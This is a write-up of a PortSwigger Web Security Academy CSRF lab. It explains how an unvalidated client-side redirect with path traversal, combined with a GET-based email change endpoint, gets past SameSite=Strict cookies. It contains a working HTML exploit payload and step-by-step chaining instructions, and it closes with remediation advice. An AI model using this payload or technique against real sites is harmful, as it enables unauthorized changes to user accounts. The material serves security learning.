# Lab: SameSite Strict Bypass via Client-Side Redirect

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Category:** Cross-Site Request Forgery (CSRF)  
**Technique:** SameSite Strict Bypass using Client-Side Redirect and Path Traversal  
**Status:** Solved

---

## 1. Vulnerability Overview

This lab demonstrates how an application using `SameSite=Strict` session cookies can still be vulnerable to Cross-Site Request Forgery (CSRF) due to an insecure client-side redirect and a state-changing GET endpoint.

The application explicitly sets the session cookie with `SameSite=Strict`, which normally prevents the browser from including the authenticated session cookie in cross-site requests.

However, the application contains a client-side redirect mechanism on its blog comment confirmation page. The redirect destination is dynamically constructed using an attacker-controllable `postId` parameter without proper validation.

By manipulating this parameter with path traversal sequences, it is possible to redirect the victim's browser to an arbitrary endpoint on the same site.

Additionally, the email change endpoint accepts GET requests and performs a state-changing operation without requiring a CSRF token.

By chaining these weaknesses, an attacker can make the victim's browser send an authenticated request despite the SameSite=Strict restriction.

### Identified weaknesses

1. Missing unpredictable CSRF token in the email change request.
2. Sensitive state-changing operation accessible through GET.
3. Unvalidated user-controlled input in a client-side redirect.
4. Path traversal through the redirect parameter.
5. SameSite=Strict protection bypass through a secondary same-site navigation.

---

## 2. Investigation Methodology

The investigation started by identifying the sensitive account action and understanding the application's authentication and cookie behavior.

Instead of immediately creating a CSRF payload, I investigated the application's request handling, redirect functionality, JavaScript source, and HTTP method behavior.

### Step 1: Identify the Sensitive Functionality

First, I logged into the lab using the provided credentials:

```text
Username: wiener
Password: peter
```

I navigated to the account page and interacted with the email change functionality.

Using Burp Suite, I captured the request generated when submitting a new email address.

**Captured request:**

```http
POST /my-account/change-email HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded
Cookie: session=[REDACTED]

email=abc%40gmail.com&submit=1
```

**Observations:**

- The endpoint performs a sensitive account modification.
- The request relies on the authenticated session cookie.
- The request body contains the `email` and `submit` parameters.
- No unpredictable CSRF token was present in the captured request.

**Why this step was necessary:**

Before investigating CSRF protections, it is important to identify the exact state-changing endpoint, its required parameters, and its authentication mechanism.

This request became the baseline for all subsequent testing.

### Step 2: Analyze the Server Response

After submitting the email change request, the application returned:

```http
HTTP/1.1 302 Found
Location: /my-account?id=wiener
```

Following the redirect produced:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

I manually checked the account page to confirm that the email address had changed.

**Observation:**

The application uses a redirect after processing the email change operation. The 302 response alone was not treated as proof of success; the actual account state was verified.

### Step 3: Inspect the Session Cookie Configuration

Next, I examined the response to the login request in Burp Proxy's HTTP history.

The session cookie explicitly uses:

```http
Set-Cookie: session=[REDACTED]; Secure; HttpOnly; SameSite=Strict
```

**Observation:**

The application uses `SameSite=Strict` for its session cookie.

This means the browser normally does not include the authenticated session cookie in cross-site requests.

A conventional CSRF payload hosted on an external website would therefore fail to authenticate the victim's request.

**Why this step was necessary:**

Identifying the SameSite configuration helps determine what kind of browser behavior must be investigated.

Since the application uses Strict rather than Lax, simply triggering a cross-site top-level GET navigation is not sufficient.

The next investigation focused on finding an on-site mechanism that could generate a secondary same-site request.

---

## 3. Identifying the Client-Side Redirect Gadget

### Step 4: Investigate the Blog Comment Functionality

To find an existing navigation mechanism on the target application, I explored its blog functionality.

I opened a blog post and submitted an arbitrary comment.

**Captured request:**

```http
POST /post/comment HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded
Cookie: session=[REDACTED]

postId=3&comment=test+comment&name=abc&email=abc%40gmail.com&website=https%3A%2F%2Fabc.com
```

The application accepted the comment and returned:

```http
HTTP/1.1 302 Found
Location: /post/comment/confirmation?postId=3
```

The browser subsequently requested:

```http
GET /post/comment/confirmation?postId=3
```

This returned an HTML confirmation page.

**Important observation:**

After submitting a comment, the application redirects the user to a confirmation page containing the `postId` query parameter.

The confirmation page displays a message indicating that the comment was submitted and that the browser will be redirected shortly.

**Why this feature was investigated:**

The confirmation page performs an automatic navigation after a short delay. This behavior suggested that the page might contain a client-side redirect mechanism.

A client-side redirect using attacker-controlled input could potentially act as an on-site gadget for bypassing SameSite restrictions.

### Step 5: Inspect the Confirmation Page HTML

I inspected the response body of:

```http
GET /post/comment/confirmation?postId=3
```

The relevant HTML was:

```html
<script src='/resources/js/commentConfirmationRedirect.js'></script>
<script>
    redirectOnConfirmation('/post');
</script>
```

Two important observations were made:

1. The page loads an external JavaScript file named `commentConfirmationRedirect.js`.
2. It calls `redirectOnConfirmation()` and passes `/post` as an argument.

This indicated that the actual redirect logic was implemented in an external JavaScript file rather than directly inside the HTML page.

**Next investigation step:**

I located the JavaScript file in Burp Proxy → HTTP history and inspected its response body.

### Step 6: Analyze the JavaScript Source

The following code was retrieved from:

```http
GET /resources/js/commentConfirmationRedirect.js
```

**Retrieved JavaScript:**

```javascript
redirectOnConfirmation = (blogPath) => {
    setTimeout(() => {
        const url = new URL(window.location);
        const postId = url.searchParams.get("postId");
        window.location = blogPath + '/' + postId;
    }, 3000);
}
```

**Code breakdown:**

**A. Function parameter**

```javascript
redirectOnConfirmation = (blogPath) => {
```

The function receives `/post` as its `blogPath` argument.

**B. Delayed execution**

```javascript
setTimeout(() => {
    // ...
}, 3000);
```

The redirect logic executes after approximately three seconds.

**C. Read the current URL**

```javascript
const url = new URL(window.location);
```

The current browser URL is converted into a URL object.

**D. Extract the postId parameter**

```javascript
const postId = url.searchParams.get("postId");
```

The JavaScript reads the `postId` value from the current URL's query string.

**E. Construct the redirect destination**

```javascript
window.location = blogPath + '/' + postId;
```

The application directly concatenates the supplied `postId` value with the `/post` path.

For a normal URL:

```text
/post/comment/confirmation?postId=3
```

The resulting redirect destination is:

```text
/post/3
```

**Identified vulnerability:**

The application uses the `postId` query parameter to construct a new navigation URL without validating that it contains a legitimate post identifier.

This allows attacker-controlled input to influence the client-side redirect destination.

The source and sink are:

```text
Source:
url.searchParams.get("postId")

Sink:
window.location = blogPath + '/' + postId
```

This is an unvalidated client-side redirect gadget.

---

## 4. Testing the Client-Side Redirect

### Step 7: Test Attacker-Controlled Input

After identifying the source and sink, the next step was to verify whether the `postId` parameter could influence the redirect destination.

The initial request contained:

```text
postId=3
```

Instead of using a normal post identifier, I considered an arbitrary value such as:

```text
postId=foo
```

The resulting JavaScript destination would be:

```text
/post/foo
```

This provides a simple way to investigate whether the parameter is being used directly.

An invalid destination may return a not-found response, but the important observation is whether the browser attempts to navigate to the supplied path.

### Step 8: Test Path Traversal

The next objective was to determine whether the redirect could reach an endpoint outside the expected `/post/` path.

I modified the `postId` parameter:

```text
/post/comment/confirmation?postId=1/../../my-account
```

The JavaScript constructs:

```text
/post/1/../../my-account
```

The browser normalizes the URL path by resolving the `../` segments.

The final destination becomes:

```text
/my-account
```

**Observed result:**

The browser successfully navigated to the authenticated account page.

This confirmed that the `postId` parameter could be manipulated to generate a navigation to another endpoint on the same site.

**Important distinction:**

This is URL path traversal through a client-side redirect. It is not filesystem directory traversal and does not demonstrate arbitrary file reading.

**Why this step was important:**

The path traversal test established that the redirect gadget could be used to reach the account functionality instead of being restricted to normal blog post destinations.

---

## 5. Testing Whether Email Change Supports GET

### Step 9: Convert the Original POST Request to GET

The original email change functionality used:

```http
POST /my-account/change-email
```

However, the client-side redirect uses browser navigation, which generates a GET request.

Therefore, I needed to determine whether the endpoint would accept GET and still perform the email change operation.

I sent the original request to Burp Repeater.

Then I used:

**Right-click → Change request method**

Burp converted the request body parameters into query parameters.

**Modified request:**

```http
GET /my-account/change-email?email=abc1%40gmail.com&submit=1 HTTP/1.1
Host: <LAB-HOST>
Cookie: session=[REDACTED]
```

I sent the request.

**Response:**

```http
HTTP/1.1 302 Found
Location: /my-account?id=wiener
```

After manually visiting the account page, I confirmed that the email address had changed.

**Result:**

The endpoint accepts GET requests and performs the same state-changing operation.

This is an important security weakness because a browser navigation can now trigger the sensitive operation without requiring a POST request.

**Important testing note:**

Repeater sends the request directly and does not enforce browser SameSite cookie restrictions. This test confirms that the endpoint accepts GET; it does not independently prove that the Strict cookie can be bypassed.

The browser-level behavior must be verified separately using the actual client-side redirect chain.

---

## 6. Vulnerability Chaining

At this point, three important behaviors had been identified.

| Finding | What it allows |
|---|---|
| SameSite=Strict cookie | Blocks ordinary cross-site authenticated requests |
| Client-side redirect gadget | Generates a secondary navigation within the target site |
| Path traversal | Manipulates the redirect destination |
| GET-based email change | Allows the final state-changing operation through navigation |

The next step was to combine these behaviors into a single attack.

### How the SameSite Strict bypass works

The attack begins when the victim visits the attacker's exploit server.

The attacker's page navigates the victim to the target's public comment confirmation page.

The initial navigation is cross-site, so the browser does not include the Strict session cookie.

However, the confirmation page can still load without authentication.

The page then executes its JavaScript redirect function.

Because the redirect is performed by the target page itself using `window.location`, the browser treats the resulting navigation as a new same-site navigation.

The victim's authenticated session cookie can now accompany the subsequent request.

This makes it possible to reach the sensitive email change endpoint while bypassing the original cross-site cookie restriction.

---

## 7. Proof of Concept (PoC)

After confirming the redirect behavior and GET request functionality, I created a CSRF payload using the provided PortSwigger Exploit Server.

### Final HTML Payload

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>
    <script>
        document.location =
            "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=NEW-UNIQUE-EMAIL%40example.net%26submit=1";
    </script>
</body>
</html>
```

**Important:** Replace `YOUR-LAB-ID` with the target application's hostname and `NEW-UNIQUE-EMAIL` with an email address that is not already registered.

The final email used for victim delivery must be different from the email used while testing on the researcher's own account.

### Payload Breakdown

**1. Initial navigation**

```javascript
document.location = "https://YOUR-LAB-ID.web-security-academy.net/...";
```

This initiates a top-level browser navigation to the target website.

**2. Confirmation page**

```text
/post/comment/confirmation
```

This loads the page containing the vulnerable JavaScript redirect function.

**3. Path traversal**

```text
postId=1/../../my-account/change-email
```

This manipulates the redirect destination.

The JavaScript prepends `/post/`, producing:

```text
/post/1/../../my-account/change-email
```

After browser URL normalization:

```text
/my-account/change-email
```

**4. Email parameter**

```text
email=NEW-UNIQUE-EMAIL%40example.net
```

Specifies the new email address.

`%40` represents the `@` character.

**5. Submit parameter**

```text
%26submit=1
```

The encoded ampersand is important.

The initial confirmation URL uses `postId` as its query parameter. If the ampersand were sent as an ordinary `&`, the browser would interpret `submit=1` as another parameter of the confirmation request rather than part of the value read by the JavaScript.

The JavaScript uses:

```javascript
url.searchParams.get("postId");
```

This decodes the percent-encoded value, turning `%26` into `&`.

Consequently, the final navigation contains two separate parameters:

```http
GET /my-account/change-email?email=NEW-UNIQUE-EMAIL@example.net&submit=1
```

This is why the encoded ampersand is necessary.

---

## 8. Attack Flow

The complete attack proceeds as follows:

```text
Attacker's Exploit Server
          |
          v
Victim visits the malicious page
          |
          v
Attacker-controlled JavaScript
executes document.location
          |
          v
Cross-site navigation to:
   /post/comment/confirmation
          |
          v
Initial request does not include
SameSite=Strict session cookie
          |
          v
Public confirmation page loads
          |
          v
commentConfirmationRedirect.js executes
          |
          v
Reads attacker-controlled postId
          |
          v
Constructs manipulated redirect URL
          |
          v
Browser normalizes path traversal
          |
          v
Client-side navigation to:
 /my-account/change-email
          |
          v
Same-site request includes
authenticated session cookie
          |
          v
GET request changes the victim's email
          |
          v
CSRF successfully completed
```

### Exploit Server Testing

The final HTML was placed in the Exploit Server's Body section.

Testing procedure:

1. Pasted the complete HTML payload into the Exploit Server.
2. Clicked **Store**.
3. Used **View exploit** to test the payload in my own browser.
4. Verified that the browser completed the redirect chain.
5. Checked the final email change through the account page.
6. Ensured that the final victim email was different from my own test email.
7. Clicked **Deliver exploit to victim**.
8. The lab was successfully solved.

---

## 9. Impact

An attacker can potentially modify a victim's account email address without the victim intentionally interacting with the email change functionality.

Depending on the application's account recovery and email verification mechanisms, an unauthorized email change may have further account security implications.

**Demonstrated impact in this lab:**

- Unauthorized email address modification.
- CSRF protection bypass despite the presence of SameSite=Strict cookies.

Account takeover should not be claimed without separately demonstrating that the email change actually enables account recovery or account control.

---

## 10. Remediation

### A. Prevent state-changing GET requests

GET requests should never perform sensitive state-changing operations.

The email change functionality should require an appropriate state-changing method and enforce server-side security checks.

### B. Implement CSRF token validation

Use unpredictable, session-bound CSRF tokens for sensitive actions.

The application must verify the token server-side before processing account changes.

### C. Validate redirect parameters

The application should strictly validate the `postId` parameter.

For example, if post identifiers are numeric, accept only valid numeric identifiers.

Do not concatenate untrusted values directly into navigation destinations.

### D. Avoid unsafe client-side redirects

Redirect destinations should be constructed using trusted routes or strict allowlists.

User-controlled query parameters should not be allowed to determine arbitrary navigation paths.

### E. Validate request origins

Origin and Referer validation can provide additional protection against cross-site requests.

These checks should supplement, not replace, CSRF token validation.

### F. Keep SameSite as defense-in-depth

SameSite cookie restrictions should remain enabled where appropriate.

However, applications must not rely exclusively on SameSite to protect sensitive operations.

---

## 11. Real-World Testing Reference

The following workflow can be reused when assessing CSRF vulnerabilities in authorized applications.

### Phase 1: Identify the CSRF Attack Surface

- Locate sensitive state-changing functionality.
- Capture the original request using Burp Proxy or browser DevTools.
- Identify the HTTP method, endpoint, parameters, and authentication mechanism.
- Determine whether an unpredictable CSRF token is present.
- Verify whether the action changes account state.

### Phase 2: Analyze Authentication and Cookie Protections

- Inspect the login response's Set-Cookie header.
- Identify SameSite, Secure, HttpOnly, Domain, and Path attributes.
- Determine whether the application uses Strict, Lax, or None.
- Do not assume that an absent SameSite attribute means the application is vulnerable.

### Phase 3: Investigate Alternative Request Paths

- Determine whether the sensitive endpoint accepts GET.
- Compare GET and POST behavior.
- Check whether the same state-changing operation can be reached through another application route.
- Record all required parameters.
- Verify the actual application state after each test.

### Phase 4: Search for On-Site Gadgets

Investigate application features that perform automatic navigation, such as:

- Comment confirmation pages.
- Client-side redirects.
- Redirect parameters.
- DOM-based navigation.
- Unvalidated URL parameters.
- Other JavaScript features that construct navigation destinations.

When inspecting JavaScript, prioritize identifying the source and sink.

Example:

```javascript
// Source
const postId = url.searchParams.get("postId");

// Sink
window.location = blogPath + '/' + postId;
```

Determine whether attacker-controlled input reaches a navigation sink without proper validation.

### Phase 5: Test Redirect Manipulation

- Begin with a harmless arbitrary value.
- Observe the destination generated by the JavaScript.
- Determine whether path normalization changes the destination.
- Check whether the redirect can reach another same-site endpoint.
- Distinguish client-side navigation from server-side HTTP redirects.

### Phase 6: Verify Browser-Level Behavior

Do not rely only on Burp Repeater.

Use a browser-based PoC to verify:

- Whether the initial cross-site request is unauthenticated.
- Whether the confirmation page loads without authentication.
- Whether the JavaScript creates a secondary navigation.
- Whether the session cookie accompanies the final request.
- Whether the sensitive action actually succeeds.

### Phase 7: Prove Impact Safely

- Use authorized test accounts.
- Choose a unique test email or other harmless test value.
- Verify the final state change.
- Avoid modifying another user's account outside explicitly authorized lab or assessment procedures.
- Record the browser version and relevant request/response evidence.

---

## 12. Key Learning Points

1. SameSite=Strict provides strong protection against ordinary cross-site cookie transmission, but it is not a complete substitute for CSRF protection.
2. A public page on the target site can still execute JavaScript even when its initial cross-site request does not contain the authenticated session cookie.
3. Client-side redirects can generate secondary same-site requests.
4. User-controlled query parameters must be traced from their source to their final navigation sink.
5. Path traversal sequences can manipulate client-side redirect destinations through URL path normalization.
6. State-changing GET endpoints create serious CSRF opportunities.
7. An encoded ampersand can preserve a nested parameter until JavaScript decodes it and constructs the final URL.
8. Burp Repeater is useful for testing endpoint behavior but does not enforce browser SameSite cookie policies.
9. Browser-level verification is necessary to demonstrate the complete CSRF chain.
10. Effective CSRF testing requires understanding the interaction between application logic, HTTP behavior, JavaScript navigation, and browser cookie policies.

---

## 13. Final Vulnerability Summary

| Component | Finding |
|---|---|
| Sensitive endpoint | `/my-account/change-email` |
| Original method | POST |
| Accepted method | GET |
| CSRF token | No unpredictable token observed |
| Session protection | `SameSite=Strict` |
| Redirect endpoint | `/post/comment/confirmation` |
| JavaScript source | `url.searchParams.get("postId")` |
| JavaScript sink | `window.location` |
| Redirect manipulation | Path traversal |
| Final action | Unauthorized email modification |
| Result | Successfully solved |

**Final Result:** Successfully exploited the email change functionality by chaining an unvalidated client-side redirect, path traversal, and a GET-based state-changing endpoint to bypass SameSite=Strict cookie restrictions.
